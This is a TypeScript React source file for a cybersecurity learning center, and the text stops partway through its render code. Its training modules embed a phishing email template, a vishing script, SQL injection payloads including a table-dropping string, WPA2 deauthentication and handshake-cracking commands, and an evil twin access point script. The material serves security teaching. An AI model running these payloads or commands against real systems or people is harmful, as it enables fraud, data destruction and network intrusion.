import React, { useState } from 'react';
import {
  Box,
  Typography,
  Card,
  CardContent,
  Grid,
  Button,
  Dialog,
  DialogTitle,
  DialogContent,
  Accordion,
  AccordionSummary,
  AccordionDetails,
  Chip,
  Tabs,
  Tab,
  List,
  ListItem,
  ListItemIcon,
  ListItemText,
  Paper,
  IconButton,
  LinearProgress,
  Rating,
  Alert,
} from '@mui/material';
import AttackManual from './AttackManual';
import {
  ExpandMore as ExpandMoreIcon,
  MenuBook as BookIcon,
  Security as SecurityIcon,
  School as SchoolIcon,
  Quiz as QuizIcon,
  Assignment as AssignmentIcon,
  Code as CodeIcon,
  Lightbulb as TipIcon,
  Warning as WarningIcon,
  CheckCircle as CompletedIcon,
  VideoLibrary as VideoIcon,
  Description as DocumentIcon,
  Psychology as SocialEngineeringIcon,
  Api as APIIcon,
  Wifi as WirelessIcon,
  Close as CloseIcon,
} from '@mui/icons-material';

interface LearningCenterProps {
  attackId?: string;
  onClose?: () => void;
}

interface LearningModule {
  id: string;
  title: string;
  icon: React.ComponentType<any>;
  difficulty: 'Beginner' | 'Intermediate' | 'Advanced' | 'Expert';
  estimatedTime: string;
  description: string;
  prerequisites: string[];
  chapters: Chapter[];
  quiz: QuizQuestion[];
  practicalExercises: Exercise[];
  resources: Resource[];
}

interface Chapter {
  id: string;
  title: string;
  content: string;
  codeExamples?: CodeExample[];
  tips?: string[];
  warnings?: string[];
  images?: string[];
}

interface CodeExample {
  language: string;
  title: string;
  code: string;
  explanation: string;
}

interface QuizQuestion {
  id: string;
  question: string;
  options: string[];
  correctAnswer: number;
  explanation: string;
}

interface Exercise {
  id: string;
  title: string;
  description: string;
  instructions: string[];
  expectedOutcome: string;
  difficulty: 'Easy' | 'Medium' | 'Hard';
}

interface Resource {
  type: 'video' | 'document' | 'tool' | 'website';
  title: string;
  url: string;
  description: string;
}

interface TabPanelProps {
  children?: React.ReactNode;
  index: number;
  value: number;
}

function TabPanel(props: TabPanelProps) {
  const { children, value, index, ...other } = props;
  return (
    <div
      role="tabpanel"
      hidden={value !== index}
      id={`learning-tabpanel-${index}`}
      {...other}
    >
      {value === index && <Box sx={{ p: 3 }}>{children}</Box>}
    </div>
  );
}

const LearningCenter: React.FC<LearningCenterProps> = ({ attackId, onClose }) => {
  const [selectedModule, setSelectedModule] = useState<LearningModule | null>(null);
  const [learningDialog, setLearningDialog] = useState(false);
  const [currentChapter, setCurrentChapter] = useState(0);
  const [tabValue, setTabValue] = useState(0);
  const [completedChapters, setCompletedChapters] = useState<Set<string>>(new Set());
  const [userAnswers, setUserAnswers] = useState<Record<string, number>>({});
  const [language, setLanguage] = useState<'en' | 'hi' | 'hinglish'>('en');

  const learningModules: LearningModule[] = [
    {
      id: 'social_engineering',
      title: 'Social Engineering Mastery',
      icon: SocialEngineeringIcon,
      difficulty: 'Intermediate',
      estimatedTime: '3-4 hours',
      description: 'Complete guide to understanding and testing social engineering attacks',
      prerequisites: ['Basic cybersecurity knowledge', 'Ethics in penetration testing'],
      chapters: [
        {
          id: 'intro',
          title: 'Introduction to Social Engineering',
          content: `Social engineering is the art of manipulating people to divulge confidential information or perform actions that compromise security. Unlike technical attacks that exploit software vulnerabilities, social engineering exploits human psychology and behavior.

**Key Principles:**
- Trust exploitation
- Authority manipulation  
- Urgency creation
- Fear induction
- Reciprocity abuse

**Common Targets:**
- Customer service representatives
- IT help desk staff
- Employees with system access
- Management personnel
- Third-party vendors

Social engineering attacks are often the first step in larger attack campaigns, used to gain initial access to systems or gather information for more sophisticated attacks.`,
          tips: [
            'Always verify the identity of people requesting information',
            'Be suspicious of urgent requests, especially involving money or credentials',
            'Implement proper verification procedures for sensitive operations'
          ],
          warnings: [
            'Social engineering attacks can cause significant financial and reputational damage',
            'These techniques should only be used with explicit written authorization',
            'Always follow responsible disclosure practices'
          ]
        },
        {
          id: 'phishing',
          title: 'Phishing Attacks',
          content: `Phishing is the practice of sending fraudulent emails that appear to come from reputable sources to steal sensitive information like usernames, passwords, and credit card details.

**Types of Phishing:**

1. **Email Phishing:** Mass emails targeting many users
2. **Spear Phishing:** Targeted attacks on specific individuals
3. **Whaling:** Attacks targeting high-profile executives
4. **Clone Phishing:** Legitimate emails replicated with malicious links
5. **Vishing:** Voice-based phishing over phone calls
6. **Smishing:** SMS-based phishing attacks

**Attack Anatomy:**
- Reconnaissance phase
- Email crafting
- Domain spoofing
- Social proof inclusion
- Call-to-action creation
- Data harvesting`,
          codeExamples: [
            {
              language: 'html',
              title: 'Phishing Email Template',
              code: `<!DOCTYPE html>
<html>
<head>
    <title>Security Alert - Action Required</title>
</head>
<body>
    <div style="font-family: Arial, sans-serif; max-width: 600px;">
        <h2 style="color: #d32f2f;">🔒 Security Alert</h2>
        <p>Dear Customer,</p>
        <p>We have detected suspicious activity on your account. Please verify your identity immediately to prevent account suspension.</p>
        <a href="https://secure-verification.fake-domain.com" 
           style="background: #1976d2; color: white; padding: 10px 20px; text-decoration: none;">
           Verify Account Now
        </a>
        <p><small>This link expires in 24 hours.</small></p>
    </div>
</body>
</html>`,
              explanation: 'This template uses urgency, authority, and fear to manipulate victims into clicking malicious links.'
            }
          ],
          tips: [
            'Always check sender email addresses carefully',
            'Hover over links to see actual URLs before clicking',
            'Be wary of urgent language and time pressure',
            'Verify requests through alternative communication channels'
          ]
        },
        {
          id: 'vishing',
          title: 'Voice Phishing (Vishing)',
          content: `Vishing uses voice communication to trick victims into revealing sensitive information or performing actions that compromise security.

**Common Vishing Scenarios:**

1. **Technical Support Scams**
   - Fake IT support calls
   - Remote access requests
   - Software installation tricks

2. **Financial Institution Impersonation**
   - Bank security departments
   - Credit card fraud prevention
   - Account verification calls

3. **Government Agency Impersonation**
   - IRS scams
   - Social security administration
   - Law enforcement threats

**Vishing Techniques:**
- Caller ID spoofing
- Background noise simulation
- Authority establishment
- Information gathering
- Urgency creation
- Transfer tactics`,
          codeExamples: [
            {
              language: 'text',
              title: 'Vishing Script Example',
              code: `"Hello, this is John from your bank's fraud prevention department. 
We've detected suspicious activity on your account ending in [last 4 digits]. 
For your security, I need to verify your identity. 
Can you please confirm your full account number and PIN? 
This is urgent as we need to prevent unauthorized transactions."

[Note: This script uses authority, urgency, and partial information 
to build trust and pressure the victim into compliance.]`,
              explanation: 'Attackers use psychological pressure and partial legitimate information to build credibility.'
            }
          ]
        },
        {
          id: 'pretexting',
          title: 'Pretexting Attacks',
          content: `Pretexting involves creating fabricated scenarios to engage victims and steal their information. The attacker assumes a false identity and creates a believable story to gain the victim's trust.

**Common Pretexts:**

1. **IT Support Personnel**
   - System maintenance needs
   - Security updates required
   - Password reset assistance

2. **Human Resources**
   - Employee verification
   - Benefits updates
   - Policy compliance checks

3. **Vendors/Partners**
   - Service verification
   - Account updates
   - Payment processing

4. **New Employee**
   - First day confusion
   - System access needs
   - Mentor requests

**Pretexting Process:**
1. Research and intelligence gathering
2. Identity assumption
3. Scenario development
4. Contact initiation
5. Trust building
6. Information extraction
7. Exit strategy execution`,
          tips: [
            'Research targets thoroughly on social media',
            'Use company-specific terminology and knowledge',
            'Build rapport before making requests',
            'Have believable explanations for unusual requests'
          ]
        },
        {
          id: 'physical',
          title: 'Physical Social Engineering',
          content: `Physical social engineering involves face-to-face interaction or physical presence to manipulate targets and gain unauthorized access.

**Common Techniques:**

1. **Tailgating/Piggybacking**
   - Following authorized personnel through doors
   - Carrying items to appear helpful
   - Using uniforms or badges for credibility

2. **Baiting**
   - USB drops in parking lots
   - Infected media distribution
   - Free gifts with malware

3. **Quid Pro Quo**
   - Offering services in exchange for information
   - Technical support offers
   - Survey participation rewards

4. **Shoulder Surfing**
   - Observing password entry
   - Document viewing
   - Screen watching

**Physical Access Strategies:**
- Uniform/costume utilization
- Confidence and authority projection
- Social proof leveraging
- Emergency situation creation
- Distraction techniques`,
          warnings: [
            'Physical social engineering can involve trespassing',
            'Always ensure proper legal authorization',
            'Respect privacy and personal boundaries',
            'Have emergency contacts and exit strategies'
          ]
        },
        {
          id: 'defense',
          title: 'Defense and Awareness',
          content: `Protecting against social engineering requires a combination of technical controls, policies, and most importantly, user awareness and training.

**Technical Defenses:**

1. **Email Security**
   - SPF, DKIM, DMARC implementation
   - Email filtering and scanning
   - Link analysis and sandboxing
   - Attachment scanning

2. **Web Security**
   - URL filtering
   - SSL/TLS certificate validation
   - Browser security settings
   - Safe browsing warnings

3. **Identity Verification**
   - Multi-factor authentication
   - Callback verification procedures
   - Identity confirmation protocols
   - Access logging and monitoring

**Policy and Procedures:**
- Information classification guidelines
- Verification procedures for sensitive requests
- Incident reporting processes
- Regular security awareness training
- Simulated phishing exercises

**User Training Elements:**
- Recognition of social engineering tactics
- Proper verification procedures
- Incident reporting channels
- Regular awareness updates
- Simulated attack exercises`
        }
      ],
      quiz: [
        {
          id: 'q1',
          question: 'What is the primary goal of social engineering attacks?',
          options: [
            'To exploit software vulnerabilities',
            'To manipulate people into compromising security',
            'To break encryption algorithms',
            'To perform denial of service attacks'
          ],
          correctAnswer: 1,
          explanation: 'Social engineering targets human psychology rather than technical vulnerabilities.'
        },
        {
          id: 'q2',
          question: 'Which of the following is NOT a common phishing indicator?',
          options: [
            'Urgent language requiring immediate action',
            'Generic greetings like "Dear Customer"',
            'Legitimate company email addresses',
            'Requests for sensitive information via email'
          ],
          correctAnswer: 2,
          explanation: 'Legitimate companies typically have proper email authentication and rarely request sensitive information via email.'
        },
        {
          id: 'q3',
          question: 'What is the best defense against social engineering?',
          options: [
            'Strong passwords only',
            'Firewall protection',
            'User awareness and training',
            'Antivirus software'
          ],
          correctAnswer: 2,
          explanation: 'Since social engineering targets humans, education and awareness are the most effective defenses.'
        }
      ],
      practicalExercises: [
        {
          id: 'ex1',
          title: 'Phishing Email Analysis',
          description: 'Analyze suspicious emails to identify phishing indicators',
          instructions: [
            'Examine the provided email samples',
            'Identify red flags and suspicious elements',
            'Document your findings',
            'Propose defensive measures'
          ],
          expectedOutcome: 'Ability to identify common phishing tactics and recommend appropriate responses',
          difficulty: 'Easy'
        },
        {
          id: 'ex2',
          title: 'Vishing Scenario Response',
          description: 'Practice responding to voice phishing attempts',
          instructions: [
            'Listen to recorded vishing attempts',
            'Identify manipulation techniques used',
            'Practice appropriate responses',
            'Develop verification procedures'
          ],
          expectedOutcome: 'Improved ability to handle suspicious phone calls professionally',
          difficulty: 'Medium'
        }
      ],
      resources: [
        {
          type: 'video',
          title: 'Social Engineering Awareness Training',
          url: 'https://example.com/se-training',
          description: 'Comprehensive video series on social engineering awareness'
        },
        {
          type: 'document',
          title: 'NIST Cybersecurity Framework',
          url: 'https://nist.gov/cybersecurity-framework',
          description: 'Official guidelines for cybersecurity risk management'
        },
        {
          type: 'tool',
          title: 'PhishMe Security Platform',
          url: 'https://example.com/phishme',
          description: 'Platform for phishing simulation and training'
        }
      ]
    },
    {
      id: 'api_security',
      title: 'API Security Testing',
      icon: APIIcon,
      difficulty: 'Advanced',
      estimatedTime: '4-5 hours',
      description: 'Master API security testing methodologies and OWASP API Top 10',
      prerequisites: ['HTTP protocol knowledge', 'REST API concepts', 'Basic authentication methods'],
      chapters: [
        {
          id: 'intro',
          title: 'API Security Fundamentals',
          content: `Application Programming Interfaces (APIs) are the backbone of modern applications, enabling communication between different software components. However, they also present unique security challenges.

**What makes APIs different:**
- Direct data access
- Automated interactions
- High-value targets
- Complex authentication
- Numerous endpoints

**OWASP API Security Top 10 (2023):**

1. **API1:2023 Broken Object Level Authorization**
2. **API2:2023 Broken Authentication**
3. **API3:2023 Broken Object Property Level Authorization**
4. **API4:2023 Unrestricted Resource Consumption**
5. **API5:2023 Broken Function Level Authorization**
6. **API6:2023 Unrestricted Access to Sensitive Business Flows**
7. **API7:2023 Server Side Request Forgery**
8. **API8:2023 Security Misconfiguration**
9. **API9:2023 Improper Inventory Management**
10. **API10:2023 Unsafe Consumption of APIs**

**Common API Architectures:**
- REST (Representational State Transfer)
- GraphQL
- SOAP (Simple Object Access Protocol)
- gRPC (Google Remote Procedure Call)`,
          tips: [
            'Always authenticate and authorize every API request',
            'Implement proper input validation and output filtering',
            'Use HTTPS for all API communications',
            'Apply rate limiting to prevent abuse'
          ]
        },
        {
          id: 'authentication',
          title: 'Authentication & Authorization Flaws',
          content: `API authentication and authorization vulnerabilities are among the most critical security issues, allowing attackers to access unauthorized data or functionality.

**Common Authentication Issues:**

1. **Weak Authentication Mechanisms**
   - Basic authentication over HTTP
   - Predictable API keys
   - No authentication required
   - Weak password policies

2. **JWT (JSON Web Token) Vulnerabilities**
   - Algorithm confusion attacks
   - Weak secret keys
   - No signature verification
   - Token replay attacks

3. **OAuth Implementation Flaws**
   - Insecure redirect URIs
   - State parameter missing
   - Scope manipulation
   - Token leakage

**Authorization Problems:**
- Broken Object Level Authorization (BOLA/IDOR)
- Function Level Authorization issues
- Privilege escalation
- Missing access controls`,
          codeExamples: [
            {
              language: 'python',
              title: 'JWT Token Analysis',
              code: `import jwt
import base64
import json

# Decode JWT without verification (for analysis)
def analyze_jwt(token):
    try:
        # Split token into parts
        header, payload, signature = token.split('.')
        
        # Decode header
        header_decoded = base64.urlsafe_b64decode(header + '==')
        header_json = json.loads(header_decoded)
        
        # Decode payload
        payload_decoded = base64.urlsafe_b64decode(payload + '==')
        payload_json = json.loads(payload_decoded)
        
        print("Header:", header_json)
        print("Payload:", payload_json)
        
        # Check for common vulnerabilities
        if header_json.get('alg') == 'none':
            print("⚠️ VULNERABILITY: Algorithm is 'none'")
        
        if 'exp' not in payload_json:
            print("⚠️ WARNING: No expiration time")
            
    except Exception as e:
        print(f"Error analyzing token: {e}")`,
              explanation: 'This script helps analyze JWT tokens for common vulnerabilities like algorithm confusion and missing security claims.'
            }
          ]
        },
        {
          id: 'injection',
          title: 'Injection Attacks',
          content: `API injection vulnerabilities occur when untrusted data is sent to an interpreter as part of a command or query, allowing attackers to execute unintended commands.

**Types of Injection:**

1. **SQL Injection**
   - Union-based attacks
   - Boolean-based blind attacks
   - Time-based blind attacks
   - Error-based attacks

2. **NoSQL Injection**
   - MongoDB operator injection
   - JSON injection
   - JavaScript injection

3. **Command Injection**
   - OS command execution
   - Code injection
   - Server-side template injection

4. **LDAP Injection**
   - Directory service attacks
   - Authentication bypass

**Testing Methodology:**
1. Parameter identification
2. Input validation testing
3. Payload crafting
4. Response analysis
5. Exploitation verification`,
          codeExamples: [
            {
              language: 'python',
              title: 'SQL Injection Testing',
              code: `import requests

def test_sql_injection(base_url, param_name, param_value):
    """Test for SQL injection vulnerabilities"""
    
    # Common SQL injection payloads
    payloads = [
        "' OR '1'='1",
        "'; DROP TABLE users; --",
        "' UNION SELECT 1,user(),database() --",
        "' AND SLEEP(5) --",
        "1' AND (SELECT SUBSTRING(username,1,1) FROM users WHERE id=1)='a"
    ]
    
    for payload in payloads:
        # Inject payload into parameter
        test_value = param_value + payload
        
        # Make request
        try:
            response = requests.get(
                f"{base_url}?{param_name}={test_value}",
                timeout=10
            )
            
            # Analyze response for indicators
            if "SQL syntax" in response.text:
                print(f"🚨 SQL Error detected with payload: {payload}")
            elif response.elapsed.total_seconds() > 5:
                print(f"⏱️ Time-based injection possible: {payload}")
            elif len(response.text) != len(requests.get(f"{base_url}?{param_name}={param_value}").text):
                print(f"📏 Content length difference: {payload}")
                
        except requests.exceptions.Timeout:
            print(f"⏱️ Timeout - possible time-based injection: {payload}")`,
              explanation: 'This script demonstrates automated SQL injection testing with various payload types and response analysis.'
            }
          ]
        },
        {
          id: 'rate_limiting',
          title: 'Rate Limiting & Resource Consumption',
          content: `APIs without proper rate limiting can be abused to consume excessive resources, leading to denial of service or resource exhaustion attacks.

**Rate Limiting Bypass Techniques:**

1. **IP Address Rotation**
   - Proxy chains
   - Distributed attacks
   - IPv6 usage

2. **Header Manipulation**
   - X-Forwarded-For spoofing
   - X-Real-IP manipulation
   - User-Agent rotation

3. **Authentication Token Cycling**
   - Multiple account usage
   - Token refresh abuse
   - Session management flaws

4. **Distributed Rate Limiting Bypass**
   - Botnet utilization
   - Cloud service abuse
   - CDN cache poisoning

**Testing Approach:**
1. Baseline establishment
2. Rate limit discovery
3. Bypass technique testing
4. Resource consumption measurement
5. Impact assessment`,
          codeExamples: [
            {
              language: 'python',
              title: 'Rate Limiting Test',
              code: `import asyncio
import aiohttp
import time

async def test_rate_limiting(url, concurrent_requests=100):
    """Test API rate limiting mechanisms"""
    
    async def make_request(session, request_id):
        try:
            start_time = time.time()
            async with session.get(url) as response:
                end_time = time.time()
                return {
                    'id': request_id,
                    'status': response.status,
                    'response_time': end_time - start_time,
                    'headers': dict(response.headers)
                }
        except Exception as e:
            return {
                'id': request_id,
                'error': str(e)
            }
    
    # Create concurrent requests
    async with aiohttp.ClientSession() as session:
        tasks = [
            make_request(session, i) 
            for i in range(concurrent_requests)
        ]
        
        start_time = time.time()
        results = await asyncio.gather(*tasks)
        total_time = time.time() - start_time
        
        # Analyze results
        success_count = sum(1 for r in results if r.get('status') == 200)
        rate_limited = sum(1 for r in results if r.get('status') == 429)
        
        print(f"Total requests: {concurrent_requests}")
        print(f"Successful: {success_count}")
        print(f"Rate limited: {rate_limited}")
        print(f"Total time: {total_time:.2f}s")
        print(f"Requests/second: {concurrent_requests/total_time:.2f}")`,
              explanation: 'This async script tests rate limiting by sending concurrent requests and analyzing response patterns.'
            }
          ]
        }
      ],
      quiz: [
        {
          id: 'q1',
          question: 'What is the #1 vulnerability in OWASP API Security Top 10 (2023)?',
          options: [
            'Broken Authentication',
            'Broken Object Level Authorization',
            'Injection Attacks',
            'Security Misconfiguration'
          ],
          correctAnswer: 1,
          explanation: 'Broken Object Level Authorization (BOLA/IDOR) is the top API security risk.'
        },
        {
          id: 'q2',
          question: 'Which HTTP status code typically indicates rate limiting?',
          options: ['401', '403', '429', '500'],
          correctAnswer: 2,
          explanation: 'HTTP 429 "Too Many Requests" is the standard status code for rate limiting.'
        }
      ],
      practicalExercises: [
        {
          id: 'ex1',
          title: 'JWT Security Analysis',
          description: 'Analyze JWT tokens for security vulnerabilities',
          instructions: [
            'Decode provided JWT tokens',
            'Identify security weaknesses',
            'Test for algorithm confusion',
            'Check for weak secrets'
          ],
          expectedOutcome: 'Understanding of JWT vulnerabilities and testing methods',
          difficulty: 'Medium'
        }
      ],
      resources: [
        {
          type: 'document',
          title: 'OWASP API Security Top 10',
          url: 'https://owasp.org/www-project-api-security/',
          description: 'Official OWASP API security documentation'
        },
        {
          type: 'tool',
          title: 'Postman',
          url: 'https://postman.com',
          description: 'API development and testing platform'
        }
      ]
    },
    {
      id: 'wireless_security',
      title: 'Wireless Network Security',
      icon: WirelessIcon,
      difficulty: 'Advanced',
      estimatedTime: '5-6 hours',
      description: 'Comprehensive guide to wireless security testing and WiFi penetration testing',
      prerequisites: ['Networking fundamentals', 'Linux command line', 'Wireless protocols knowledge'],
      chapters: [
        {
          id: 'intro',
          title: 'Wireless Security Fundamentals',
          content: `Wireless networks present unique security challenges due to their broadcast nature and the difficulty of controlling physical access to the transmission medium.

**Key Wireless Security Concepts:**

1. **Wireless Standards:**
   - 802.11a/b/g/n/ac/ax (WiFi 6)
   - Bluetooth (802.15.1)
   - Zigbee (802.15.4)
   - Cellular (3G/4G/5G)

2. **Security Protocols:**
   - WEP (Wired Equivalent Privacy) - Deprecated
   - WPA (WiFi Protected Access)
   - WPA2 (WiFi Protected Access 2)
   - WPA3 (WiFi Protected Access 3)
   - Enterprise authentication (802.1X)

3. **Attack Vectors:**
   - Passive reconnaissance
   - Active reconnaissance
   - Authentication attacks
   - Encryption attacks
   - Man-in-the-middle attacks
   - Denial of service attacks

**Wireless Network Components:**
- Access Points (APs)
- Wireless clients
- Wireless controllers
- Authentication servers (RADIUS)
- Certificate authorities`,
          tips: [
            'Always use WPA3 when available, WPA2 as minimum',
            'Implement strong pre-shared keys or enterprise authentication',
            'Regularly update firmware on wireless devices',
            'Monitor for rogue access points'
          ],
          warnings: [
            'Wireless attacks can affect other users on the same frequency',
            'Some attacks may violate local regulations',
            'Always ensure proper authorization before testing',
            'Be aware of spectrum regulations in your area'
          ]
        },
        {
          id: 'reconnaissance',
          title: 'Wireless Reconnaissance',
          content: `Wireless reconnaissance involves gathering information about wireless networks and their security posture without directly attacking them.

**Passive Reconnaissance:**
- War driving/walking
- Signal strength measurement
- Network discovery
- Client identification
- Encryption analysis

**Active Reconnaissance:**
- Probe request injection
- Authentication attempts
- Association testing
- Management frame analysis

**Tools and Techniques:**

1. **Aircrack-ng Suite:**
   - airodump-ng: Network discovery
   - aireplay-ng: Packet injection
   - aircrack-ng: Password cracking
   - airtun-ng: Virtual interface creation

2. **Kismet:**
   - Wireless network detector
   - Packet capture and analysis
   - GPS integration
   - Multiple radio support

3. **Wireshark:**
   - Protocol analysis
   - Packet inspection
   - Traffic analysis
   - Security assessment`,
          codeExamples: [
            {
              language: 'bash',
              title: 'Wireless Network Discovery',
              code: `#!/bin/bash

# Enable monitor mode on wireless interface
sudo airmon-ng start wlan0

# Scan for wireless networks
sudo airodump-ng wlan0mon

# Capture specific network traffic
sudo airodump-ng -c 6 --bssid AA:BB:CC:DD:EE:FF -w capture wlan0mon

# Analyze captured data
aircrack-ng -w wordlist.txt capture-01.cap

# Disable monitor mode
sudo airmon-ng stop wlan0mon`,
              explanation: 'This script demonstrates basic wireless reconnaissance and packet capture using the Aircrack-ng suite.'
            }
          ]
        },
        {
          id: 'wpa_attacks',
          title: 'WPA/WPA2 Attacks',
          content: `WPA and WPA2 are the current standard security protocols for WiFi networks. While significantly more secure than WEP, they still have vulnerabilities that can be exploited.

**Attack Methods:**

1. **Four-Way Handshake Capture:**
   - Passive capture during client connection
   - Deauthentication to force reconnection
   - Dictionary/brute force attacks on captured handshake
   - Rainbow table attacks

2. **WPS (WiFi Protected Setup) Attacks:**
   - PIN brute forcing (Reaver)
   - Pixie dust attacks
   - WPS PIN recovery

3. **PMKID Attacks:**
   - Hashcat PMKID cracking
   - No client connection required
   - Works against routers with roaming enabled

4. **Enterprise Attacks:**
   - EAP method analysis
   - Certificate validation bypass
   - RADIUS server attacks
   - Evil twin attacks

**Attack Process:**
1. Target identification
2. Handshake capture
3. Wordlist preparation
4. Offline cracking
5. Network access verification`,
          codeExamples: [
            {
              language: 'bash',
              title: 'WPA2 Handshake Capture and Crack',
              code: `#!/bin/bash

# Step 1: Start monitor mode
sudo airmon-ng start wlan0

# Step 2: Identify target network
sudo airodump-ng wlan0mon

# Step 3: Capture handshake
sudo airodump-ng -c 6 --bssid AA:BB:CC:DD:EE:FF -w handshake wlan0mon

# Step 4: Force client reconnection (in another terminal)
sudo aireplay-ng -0 5 -a AA:BB:CC:DD:EE:FF wlan0mon

# Step 5: Crack captured handshake
aircrack-ng -w /usr/share/wordlists/rockyou.txt handshake-01.cap

# Alternative: Using hashcat for GPU acceleration
hcxpcapngtool -o hash.hc22000 handshake-01.cap
hashcat -m 22000 hash.hc22000 /usr/share/wordlists/rockyou.txt`,
              explanation: 'This demonstrates the complete process of capturing and cracking WPA2 handshakes using common tools.'
            }
          ]
        },
        {
          id: 'evil_twin',
          title: 'Evil Twin and Rogue AP Attacks',
          content: `Evil twin attacks involve creating a malicious access point that impersonates a legitimate network to capture user credentials and traffic.

**Evil Twin Attack Components:**

1. **Rogue Access Point Setup:**
   - Hardware requirements
   - Software configuration
   - SSID cloning
   - MAC address spoofing

2. **Captive Portal Creation:**
   - Web-based authentication mimicry
   - Credential harvesting
   - Certificate presentation
   - SSL/TLS configuration

3. **Traffic Interception:**
   - Man-in-the-middle positioning
   - SSL stripping
   - DNS spoofing
   - Session hijacking

4. **Victim Interaction:**
   - Social engineering
   - Legitimate network disruption
   - Signal strength optimization
   - Timing considerations

**Tools for Evil Twin Attacks:**
- hostapd: Access point daemon
- dnsmasq: DHCP and DNS server
- Apache/nginx: Web server for captive portal
- SSLstrip: SSL/TLS downgrade attacks
- Fluxion: Automated evil twin framework`,
          codeExamples: [
            {
              language: 'bash',
              title: 'Evil Twin Setup',
              code: `#!/bin/bash

# Create evil twin access point configuration
cat > /tmp/hostapd.conf << EOF
interface=wlan0
driver=nl80211
ssid=FreeWiFi
hw_mode=g
channel=6
macaddr_acl=0
auth_algs=1
ignore_broadcast_ssid=0
wpa=2
wpa_passphrase=password123
wpa_key_mgmt=WPA-PSK
wpa_pairwise=TKIP
rsn_pairwise=CCMP
EOF

# Start access point
sudo hostapd /tmp/hostapd.conf &

# Configure DHCP server
sudo dnsmasq --interface=wlan0 --dhcp-range=192.168.1.2,192.168.1.30,255.255.255.0,12h

# Enable IP forwarding
echo 1 | sudo tee /proc/sys/net/ipv4/ip_forward

# Set up iptables rules for traffic redirection
sudo iptables -t nat -A POSTROUTING -o eth0 -j MASQUERADE
sudo iptables -A FORWARD -i wlan0 -o eth0 -j ACCEPT`,
              explanation: 'This script sets up a basic evil twin access point with DHCP and NAT forwarding capabilities.'
            }
          ]
        }
      ],
      quiz: [
        {
          id: 'q1',
          question: 'Which wireless security protocol is considered most secure?',
          options: ['WEP', 'WPA', 'WPA2', 'WPA3'],
          correctAnswer: 3,
          explanation: 'WPA3 is the latest and most secure wireless security protocol.'
        },
        {
          id: 'q2',
          question: 'What is required to crack a WPA2 password offline?',
          options: [
            'Direct access to the router',
            'A captured four-way handshake',
            'Physical access to clients',
            'Administrative credentials'
          ],
          correctAnswer: 1,
          explanation: 'A captured four-way handshake contains the encrypted password hash needed for offline cracking.'
        }
      ],
      practicalExercises: [
        {
          id: 'ex1',
          title: 'Wireless Network Audit',
          description: 'Perform a comprehensive wireless security audit',
          instructions: [
            'Scan for available wireless networks',
            'Identify security protocols in use',
            'Test for WPS vulnerabilities',
            'Attempt handshake capture',
            'Document findings and recommendations'
          ],
          expectedOutcome: 'Complete wireless security assessment report',
          difficulty: 'Hard'
        }
      ],
      resources: [
        {
          type: 'tool',
          title: 'Aircrack-ng',
          url: 'https://aircrack-ng.org',
          description: 'Complete suite of tools for WiFi network security assessment'
        },
        {
          type: 'document',
          title: 'WiFi Security Best Practices',
          url: 'https://example.com/wifi-security',
          description: 'Comprehensive guide to securing wireless networks'
        }
      ]
    }
  ];

  const handleTabChange = (_event: React.SyntheticEvent, newValue: number) => {
    setTabValue(newValue);
  };

  const handleModuleSelect = (module: LearningModule) => {
    setSelectedModule(module);
    setLearningDialog(true);
    setCurrentChapter(0);
    setTabValue(0);
  };

  const handleChapterComplete = (chapterId: string) => {
    setCompletedChapters(prev => new Set([...prev, chapterId]));
  };

  const handleQuizAnswer = (questionId: string, answer: number) => {
    setUserAnswers(prev => ({ ...prev, [questionId]: answer }));
  };

  const calculateQuizScore = () => {
    if (!selectedModule) return 0;
    const correct = selectedModule.quiz.filter(
      q => userAnswers[q.id] === q.correctAnswer
    ).length;
    return (correct / selectedModule.quiz.length) * 100;
  };

  const getDifficultyColor = (difficulty: string) => {
    switch (difficulty) {
      case 'Beginner': return '#4caf50';
      case 'Intermediate': return '#ff9800';
      case 'Advanced': return '#ff5722';
      case 'Expert': return '#f44336';
      default: return '#9e9e9e';
    }
  };

  return (
    <Box sx={{ width: '100%' }}>
      {/* Header */}
      <Box sx={{ mb: 4 }}>
        <Typography variant="h4" gutterBottom sx={{ fontWeight: 'bold', display: 'flex', alignItems: 'center' }}>
          <BookIcon sx={{ mr: 2, fontSize: 40 }} />
          Cybersecurity Learning Center
        </Typography>
        <Typography variant="subtitle1" color="text.secondary">
          Master cybersecurity through comprehensive, hands-on learning modules
        </Typography>
      </Box>

      {/* Learning Modules Grid */}
      <Grid container spacing={3}>
        {learningModules.map((module) => {
          const IconComponent = module.icon;
          const completedCount = module.chapters.filter(
            chapter => completedChapters.has(chapter.id)
          ).length;
          const progress = (completedCount / module.chapters.length) * 100;

          return (
            <Grid item xs={12} md={6} lg={4} key={module.id}>
              <Card 
                sx={{ 
                  height: '100%',
                  cursor: 'pointer',
                  '&:hover': {
                    boxShadow: 4,
                    transform: 'translateY(-4px)',
                    transition: 'all 0.3s ease'
                  }
                }}
                onClick={() => handleModuleSelect(module)}
              >
                <CardContent>
                  <Box sx={{ display: 'flex', alignItems: 'center', mb: 2 }}>
                    <IconComponent 
                      sx={{ 
                        mr: 2, 
                        fontSize: 36,
                        color: getDifficultyColor(module.difficulty)
                      }} 
                    />
                    <Box sx={{ flexGrow: 1 }}>
                      <Typography variant="h6" sx={{ fontWeight: 'bold' }}>
                        {module.title}
                      </Typography>
                      <Typography variant="caption" color="text.secondary">
                        {module.estimatedTime} • {module.chapters.length} chapters
                      </Typography>
                    </Box>
                  </Box>

                  <Typography variant="body2" paragraph sx={{ minHeight: 60 }}>
                    {module.description}
                  </Typography>

                  <Box sx={{ mb: 2 }}>
                    <Chip 
                      label={module.difficulty}
                      size="small"
                      sx={{ 
                        backgroundColor: getDifficultyColor(module.difficulty),
                        color: 'white',
                        mr: 1
                      }}
                    />
                    <Typography variant="caption" color="text.secondary">
                      Progress: {progress.toFixed(0)}%
                    </Typography>
                    <LinearProgress 
                      variant="determinate" 
                      value={progress}
                      sx={{ mt: 1, height: 6, borderRadius: 3 }}
                    />
                  </Box>

                  <Button
                    variant="contained"
                    startIcon={<SchoolIcon />}
                    fullWidth
                    sx={{ mt: 1 }}
                  >
                    Start Learning
                  </Button>
                </CardContent>
              </Card>
            </Grid>
          );
        })}
      </Grid>

      {/* Learning Module Dialog */}
      <Dialog 
        open={learningDialog} 
        onClose={() => setLearningDialog(false)}
        maxWidth="lg"
        fullWidth
        PaperProps={{
          sx: { height: '90vh' }
        }}
      >
        <DialogTitle>
          <Box sx={{ display: 'flex', alignItems: 'center', justifyContent: 'space-between' }}>
            <Box sx={{ display: 'flex', alignItems: 'center' }}>
              {selectedModule && <selectedModule.icon sx={{ mr: 2 }} />}
              <Typography variant="h6">
                {selectedModule?.title}
